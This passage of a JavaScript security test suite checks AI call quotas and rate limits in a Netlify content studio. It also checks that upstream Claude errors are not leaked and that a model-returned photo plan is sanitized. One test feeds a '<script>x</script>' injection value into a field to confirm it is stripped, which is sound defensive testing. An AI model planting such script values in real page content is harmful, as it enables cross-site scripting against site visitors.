    m = lm.matchProductLink(g('No links here.', 'https://chosenfoods.com/products/avocado-oil'), oil, AFF);
    ok(m.how === '' && m.tied.length === 0, 'a guide that only cites the product under Sources has no link to swap', m.how);
  } finally {
    await call(drafts, 'studio-drafts', { action: 'delete', id: d.id });
  }

  // ---------- 7. AI: quota and generic errors ----------
  console.log('AI quota and errors');
  const quotaFn = handlers['studio-quota'];
  const studio = require('../netlify/functions/lib/studio.js');
  const session = require('crypto').createHash('sha256').update(cookie.split('=')[1]).digest('hex').slice(0, 32);
  await studio.store.del(`quota/${session}.json`);
  await studio.store.del('quota/team.json');
  let last;
  for (let i = 0; i < 31; i++) last = await quotaFn(request('/.netlify/functions/studio-quota', { body: {}, cookie }));
  ok(last.status === 429, 'the 31st AI call in an hour from one sign-in is refused (429)', last.status);
  await studio.store.del(`quota/${session}.json`);
  await studio.store.setJSON('quota/team.json', { hour: Math.floor(Date.now() / 3600000), h: 60, day: Math.floor(Date.now() / 86400000), d: 60 });
  last = await quotaFn(request('/.netlify/functions/studio-quota', { body: {}, cookie }));
  ok(last.status === 429, 'the team-wide cap (60 an hour) holds for any sign-in, so signing in again does not reset it', last.status);
  await studio.store.del('quota/team.json');

  process.env.ANTHROPIC_API_KEY = 'sk-ant-test-not-a-real-key';
  const realFetch = globalThis.fetch;
  let claudeCalls = 0;
  globalThis.fetch = async (url, init) => {
    const u = String(url);
    if (u.includes('/studio-quota')) return quotaFn(new Request(u, { method: 'POST', headers: init.headers, body: init.body }));
    if (u.startsWith('https://api.anthropic.com/')) {
      claudeCalls++;
      return new Response(JSON.stringify({ type: 'error', error: { type: 'api_error', message: 'LEAKY-UPSTREAM-DETAIL key=sk-ant-xyz' } }), { status: 500, headers: { 'content-type': 'application/json' } });
    }
    return realFetch(url, init);
  };
  try {
    r = await ai(aiReq({ cookie }));
    const text = await r.text();
    ok(claudeCalls === 1 && /"t":"error"/.test(text), 'an upstream Claude error ends the stream with an error line');
    ok(!/LEAKY|sk-ant/.test(text) && /status 500/.test(text), 'the error names only the status, never the upstream body');
    // The photo plan: no web search, and the reply is reduced to plain capped strings.
    let sentBody = null;
    const failing = globalThis.fetch;
    globalThis.fetch = async (url, init) => {
      if (String(url).startsWith('https://api.anthropic.com/')) {
        sentBody = JSON.parse(init.body);
        const plan = { style: 'Bright <script>x</script>', images: [{ name: 'hero', aspect: '9:9', after: 'Intro', alt: 'A kettle', prompt: 'An unbranded kettle', extra: 'dropped' }] };
        return new Response(JSON.stringify({ content: [{ type: 'text', text: `<photos>${JSON.stringify(plan)}</photos>` }], stop_reason: 'end_turn', usage: {} }), { status: 200 });
      }
      return failing(url, init);
    };
    r = await ai(request('/studio/api/ai', { body: { task: 'photos', md: '---\nslug: t\n---\nBody' }, cookie }));
    const done = (await r.text()).split('\n').filter(Boolean).map(l => JSON.parse(l)).find(m => m.t === 'done');
    globalThis.fetch = failing;
    ok(sentBody && !sentBody.tools, "the 'photos' task calls Claude without web search", sentBody && JSON.stringify(sentBody.tools));
    ok(done && done.photos && done.photos.images[0].aspect === '3:2' && !/[<>]/.test(done.photos.style) && !('extra' in done.photos.images[0]), 'the photo plan comes back cleaned', JSON.stringify(done && done.photos));
    const qd = await studio.store.getJSON(`quota/${session}.json`);
    await studio.store.setJSON(`quota/${session}.json`, { ...qd, h: 30 });
    claudeCalls = 0;
    r = await ai(aiReq({ cookie }));
    ok(r.status === 429 && claudeCalls === 0, 'over the quota, the AI endpoint answers 429 without calling Claude', `${r.status}, ${claudeCalls} calls`);
  } finally {
    globalThis.fetch = realFetch;
    await studio.store.del(`quota/${session}.json`);
    await studio.store.del('quota/team.json');
  }

  console.log(`\n${passed} passed, ${failed} failed`);
  console.log('Not covered here: the per-IP login limit (5 per 15 minutes) needs Netlify Blobs, so it runs only on Netlify.');
  process.exit(failed ? 1 : 0);
}

main().catch(e => { console.error('test-security crashed:', e && e.stack || e); process.exit(1); });
